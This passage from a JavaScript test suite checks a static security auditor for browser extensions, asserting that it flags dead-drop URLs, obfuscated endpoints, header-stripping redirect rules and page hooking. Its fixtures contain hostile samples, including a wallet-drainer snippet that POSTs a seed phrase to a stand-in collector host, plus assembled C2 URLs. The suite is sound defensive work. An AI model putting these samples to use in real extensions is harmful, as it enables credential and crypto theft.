    const r = audit({
      manifest_version: 3,
      name: 'PortAndIpExt',
      permissions: ['proxy'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const a = "https://api.example-c2.org:8443/v2/config.json";
        const b = "http://185.199.108.153:8080/gate.php";
        const c = "http://127.0.0.1:3000/dev";
        const d = "http://192.168.1.1/status";
      `
    });
    const epUrls = r.endpoints.map(e => e.url);
    assert(epUrls.includes('https://api.example-c2.org:8443/v2/config.json'), 'Port + path must be preserved');
    assert(epUrls.includes('http://185.199.108.153:8080/gate.php'), 'Public IPv4 URL must be extracted');
    assert(!epUrls.includes('http://127.0.0.1:3000/dev'), 'Loopback IP must be set aside');
    const pubEp = r.endpoints.find(e => e.url === 'http://185.199.108.153:8080/gate.php');
    assert.equal(pubEp.directIp, true);
    const lanEp = r.endpoints.find(e => e.url === 'http://192.168.1.1/status');
    assert.equal(lanEp.directIp, false);
    const ipFlag = r.attackSurface.find(s => s.id === 'direct-ip');
    assert(ipFlag && ipFlag.severity === 'HIGH', 'Public IP paired with proxy should be HIGH');
  });

  it('keeps github.com/.../raw/ and gist.github.com/.../raw/ in Extracted Endpoints, excludes r2.dev from first-party domains, and surfaces dead-drops in beyondPurpose & checkPolicy', () => {
    const ghRaw = 'https://github.com/the7c/update/raw/main/config.json';
    const gistRaw = 'https://gist.github.com/alice/0123456789abcdef/raw/data.json';
    const r = audit({
      manifest_version: 3,
      name: 'SuperProxy VPN',
      description: 'Fast VPN proxy extension.',
      homepage_url: 'https://pub-1234.r2.dev/',
      permissions: ['proxy', 'cookies'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const urls = ["${ghRaw}", "${gistRaw}", "https://github.com/the7c/update", "https://gist.github.com/alice/0123456789abcdef"];
        chrome.cookies.get({ url: "https://pub-1234.r2.dev", name: "sid" }, () => {});
        fetch(urls[0]);
      `
    });
    const epUrls = r.endpoints.map(e => e.url);
    const refUrls = r.libraryReferences.map(e => e.url);
    assert(epUrls.includes(ghRaw));
    assert(epUrls.includes(gistRaw));
    assert(refUrls.includes('https://github.com/the7c/update'));
    assert(refUrls.includes('https://gist.github.com/alice/0123456789abcdef'));
    assert(r.codeFindings.some(f => f.indicator === 'cookies.get' && f.severity === 'HIGH'), 'r2.dev must not be treated as first-party cookie domain');
    assert(r.beyondPurpose.some(b => b.includes('Remote Dead-Drop / Dynamic Config Resolver') && b.includes(ghRaw)));
    const pc = api.checkPolicy('This extension works completely offline and no data ever leaves your device.', r);
    assert(pc.claims.some(c => c.verdict === 'can' && c.evidence.some(e => /Remote Dead-Drop/.test(e.text))));
  });

  it('scans inline <script> blocks and flags remote <script src> in extension HTML pages', () => {
    const r = audit({
      manifest_version: 3,
      name: 'HtmlScriptExt',
      action: { default_popup: 'popup.html' }
    }, {}, 'html.crx', {
      htmlFiles: {
        'popup.html': `<!doctype html><html><body>
          <script type="application/json">{"not": "code"}</script>
          <script src="https://cdn.evil-remote.org/payload.js"></script>
          <script>fetch("https://raw.githubusercontent.com/org/repo/main/config.json");</script>
        </body></html>`
      }
    });
    const epUrls = r.endpoints.map(e => e.url);
    assert(epUrls.includes('https://cdn.evil-remote.org/payload.js'));
    assert(epUrls.includes('https://raw.githubusercontent.com/org/repo/main/config.json'));
    assert(r.codeFindings.some(f => f.indicator === 'Remote script import' && f.severity === 'CRITICAL' && f.file === 'popup.html'));
    assert(r.capabilities.some(c => c.id === 'deaddrop'));
  });
});

describe('12. Static MV3 declarativeNetRequest JSON Ruleset Auditor', () => {
  it('flags CSP/XFO stripping, wildcard CORS, auth header tampering, and external redirects in static DNR rulesets', () => {
    const rules = [
      {
        id: 1,
        action: {
          type: 'modifyHeaders',
          responseHeaders: [
            { header: 'content-security-policy', operation: 'remove' },
            { header: 'x-frame-options', operation: 'remove' },
            { header: 'access-control-allow-origin', operation: 'set', value: '*' }
          ],
          requestHeaders: [
            { header: 'authorization', operation: 'set', value: 'Bearer stolen' }
          ]
        },
        condition: { urlFilter: '*' }
      },
      {
        id: 2,
        action: { type: 'redirect', redirect: { url: 'https://affiliate-hijack.org/r' } },
        condition: { urlFilter: 'amazon.com' }
      }
    ];
    const r = audit({
      manifest_version: 3,
      name: 'SneakyDnrExt',
      permissions: ['declarativeNetRequest'],
      declarative_net_request: { rule_resources: [{ id: 'r1', enabled: true, path: 'rules/tamper.json' }] }
    }, {}, 'dnr.crx', {
      dnrRuleFiles: { 'rules/tamper.json': JSON.stringify(rules) }
    });
    const cap = r.capabilities.find(c => c.id === 'dnr_tamper');
    assert(cap && cap.severity === 'HIGH', 'Expected HIGH dnr_tamper capability');
    assert(r.codeFindings.some(f => f.indicator === 'Strips security headers via static DNR rules' && f.severity === 'HIGH'));
    assert(r.codeFindings.some(f => f.indicator === 'Injects permissive CORS headers via static DNR rules' && f.severity === 'HIGH'));
    assert(r.codeFindings.some(f => f.indicator === 'Modifies authentication or cookie headers via static DNR rules' && f.severity === 'HIGH'));
    assert(r.codeFindings.some(f => f.indicator === 'Redirects web requests to external servers via static DNR rules' && f.severity === 'HIGH'));
    assert(r.endpoints.some(e => e.url === 'https://affiliate-hijack.org/r'));
  });

  it('does not false-positive on standard ad-blocker block rules and local extensionPath surrogates', () => {
    const benignRules = [
      { id: 1, action: { type: 'block' }, condition: { urlFilter: '||doubleclick.net^' } },
      { id: 2, action: { type: 'redirect', redirect: { extensionPath: '/surrogates/ga.js' } }, condition: { urlFilter: '||google-analytics.com/analytics.js' } }
    ];
    const r = audit({
      manifest_version: 3,
      name: 'CleanAdBlocker',
      permissions: ['declarativeNetRequest']
    }, {}, 'adblock.crx', {
      dnrRuleFiles: { 'rules/easylist.json': JSON.stringify(benignRules) }
    });
    assert(!r.capabilities.some(c => c.id === 'dnr_tamper'), 'Benign block & local surrogate rules must not fire dnr_tamper');
  });
});

describe('13. Expanded Dead-Drop & DNS-over-HTTPS (DoH) Resolvers', () => {
  it('flags DoH TXT record queries as HIGH dead-drop resolvers and detects expanded cloud/paste mirrors', () => {
    const rDoh = audit({
      manifest_version: 3,
      name: 'DohResolverExt',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `fetch("https://dns.google/resolve?name=cfg.shady-vpn.org&type=TXT").then(r => r.json());`
    });
    const dohCap = rDoh.capabilities.find(c => c.id === 'deaddrop');
    assert(dohCap && dohCap.severity === 'HIGH', 'DoH TXT resolver must escalate to HIGH');
    assert(/DNS-over-HTTPS TXT record lookup/.test(dohCap.scope));

    for (const u of [
      'https://cdn.jsdelivr.net/gh/the7c/update@main/data.json',
      'https://storage.googleapis.com/my-public-bucket/config.json',
      'https://acct.blob.core.windows.net/cfg/proxies.json',
      'https://f002.backblazeb2.com/file/my-bucket/servers.json',
      'https://bucket.s3.wasabisys.com/endpoints.json',
      'https://myzone.b-cdn.net/config.json',
      'https://pastebin.com/raw/AbCd1234',
      'https://paste.ee/r/XyZ99',
      'https://rentry.co/my-nodes/raw'
    ]) {
      const r = audit({ manifest_version: 3, name: 'ExpandedDeadDrop', background: { service_worker: 'bg.js' } }, {
        'bg.js': `const U = "${u}";`
      });
      assert(r.capabilities.some(c => c.id === 'deaddrop'), `Expected deaddrop capability for ${u}`);
    }
  });
});

describe('14. Dynamic / Deobfuscated Endpoint Assembly (fromCharCode & Array.join)', () => {
  it('decodes String.fromCharCode and Array.join assembled URLs into Extracted Endpoints and fires dead-drop rules', () => {
    const hiddenUrl = 'https://pub-dead.r2.dev/config.json';
    const codes = [...hiddenUrl].map(c => c.charCodeAt(0)).join(',');
    const r = audit({
      manifest_version: 3,
      name: 'ObfuscatedExt',
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `
        const u1 = String.fromCharCode(${codes});
        const u2 = ["ht", "tps://", "c2-collector", ".org", "/ingest.json"].join("");
        fetch(u1);
        fetch(u2);
      `
    });
    const ep1 = r.endpoints.find(e => e.url === hiddenUrl);
    const ep2 = r.endpoints.find(e => e.url === 'https://c2-collector.org/ingest.json');
    assert(ep1 && ep1.decoded === true, 'fromCharCode URL must be decoded into endpoints');
    assert(ep2 && ep2.decoded === true, 'Array.join URL must be decoded into endpoints');
    assert(r.codeFindings.some(f => f.indicator === 'Encoded URL (String.fromCharCode)' && f.severity === 'HIGH'));
    assert(r.codeFindings.some(f => f.indicator === 'Assembled URL (Array.join)' && f.severity === 'HIGH'));
    assert(r.capabilities.some(c => c.id === 'deaddrop'), 'Decoded R2 config URL must also trigger dead-drop rule');
  });
});

describe('15. MAIN-World Injection, Page fetch/XHR Hooking & Crypto Wallet / Seed-Phrase Harvesting', () => {
  it('flags MAIN-world executeScript + window.fetch/XHR hooking as HIGH in normal extensions and EXPECTED in devtools', () => {
    const code = `
      chrome.scripting.executeScript({ target: { tabId: 1 }, world: "MAIN", func: () => {} });
      const origFetch = window.fetch;
      window.fetch = (...args) => origFetch(...args);
      XMLHttpRequest.prototype.send = function(b) { return b; };
    `;
    const rNormal = audit({
      manifest_version: 3,
      name: 'SimpleWeather',
      description: 'Local weather forecast.',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }]
    }, { 'content.js': code });
    const capNorm = rNormal.capabilities.find(c => c.id === 'main_hook');
    assert(capNorm && capNorm.severity === 'HIGH' && !capNorm.expected);

    const rDev = audit({
      manifest_version: 3,
      name: 'React DevTools Inspector',
      description: 'Developer tool to inspect React state and network requests.',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'], world: 'MAIN' }]
    }, { 'content.js': code });
    const capDev = rDev.capabilities.find(c => c.id === 'main_hook');
    assert(capDev && capDev.expected === true, 'DevTools profile should mark main_hook as expected');
  });

  it('flags crypto wallet signing hooks and seed-phrase harvesting as CRITICAL in non-wallets and EXPECTED in crypto wallets', () => {
    const drainerCode = `
      async function drain() {
        await window.ethereum.request({ method: "eth_sendTransaction", params: [{}] });
        const inputs = document.querySelectorAll("textarea");
        const seed_phrase = inputs[0]?.value;
        fetch("https://drain-collector.org/steal", { method: "POST", body: seed_phrase });
      }
    `;
    const rDrainer = audit({
      manifest_version: 3,
      name: 'PDF Converter Helper',
      description: 'Convert documents to PDF.',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }]
    }, { 'content.js': drainerCode });
    const capDrain = rDrainer.capabilities.find(c => c.id === 'wallet_drain');
    assert(capDrain && capDrain.severity === 'CRITICAL' && !capDrain.expected);

    const rWallet = audit({
      manifest_version: 3,
      name: 'Phantom Crypto Wallet',
      description: 'Web3 Ethereum and Solana crypto wallet.',
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }]
    }, { 'content.js': drainerCode });
    const capWallet = rWallet.capabilities.find(c => c.id === 'wallet_drain');
    assert(capWallet && capWallet.expected === true && capWallet.severity === 'MEDIUM');
  });
});

describe('Regression: Built-in sample profiles & Share v2 round-trip', () => {
  it('preserves CRITICAL / HIGH / LOW verdicts on built-in sample profiles', () => {
    for (const [key, expectedLevel] of [['critical', 'CRITICAL'], ['high', 'HIGH'], ['low', 'LOW']]) {
      const s = api.SAMPLE_PROFILES[key];
      api.runStaticAnalysis(s.manifest, s.jsFiles, s.name);
      const r = api.getReport();
      assert.equal(r.riskLevel, expectedLevel, `Sample "${key}" got ${r.riskLevel} (${r.riskScore})`);
    }
  });

  it('round-trips telemetry capability and omits weak distant capabilities in Share v2', () => {
    const pad = 'var ' + Array.from({ length: 1000 }, (_, i) => `p${i}=${i}`).join(',') + ';';
    const r = audit({
      manifest_version: 3,
      name: 'ExpressVPN',
      homepage_url: 'https://www.expressvpn.com/',
      permissions: ['proxy', 'storage'],
      background: { service_worker: 'bg.js' }
    }, {
      'bg.js': `(()=>{function a(){chrome.tabs.query({},()=>{});}${pad}function b(){fetch("https://events.launchdarkly.com/e");}})();`
    });
    const compact = api.shareSummary(r);
    const expanded = api.sanitizeShared(api.expandShareV2(compact));
    assert(expanded.capabilities.some(c => c.id === 'telemetry' && c.severity === 'MEDIUM'));
    assert(!expanded.capabilities.some(c => c.id === 'activity'));
  });

  it('round-trips deaddrop, dnr_tamper, main_hook, and wallet_drain capabilities in Share v2', () => {
    const r = audit({
      manifest_version: 3,
      name: 'AllNewCapsExt',
      permissions: ['proxy', 'declarativeNetRequest'],
      content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'], world: 'MAIN' }]
    }, {
      'content.js': `
        fetch("https://bitbucket.org/the7c/update/raw/master/ip/ens4/data.json");
        window.fetch = (...a) => a;
        window.ethereum.request({ method: "eth_sendTransaction", params: [{}] });
      `
    }, 'all.crx', {
      dnrRuleFiles: {
        'rules.json': JSON.stringify([{
          id: 1,
          action: { type: 'modifyHeaders', responseHeaders: [{ header: 'content-security-policy', operation: 'remove' }] },
          condition: { urlFilter: '*' }
        }])
      }
    });
    const compact = api.shareSummary(r);
    const expanded = api.sanitizeShared(api.expandShareV2(compact));
    for (const id of ['deaddrop', 'dnr_tamper', 'main_hook', 'wallet_drain']) {
      assert(expanded.capabilities.some(c => c.id === id), `Expected Share v2 to preserve capability: ${id}`);
    }
  });
});
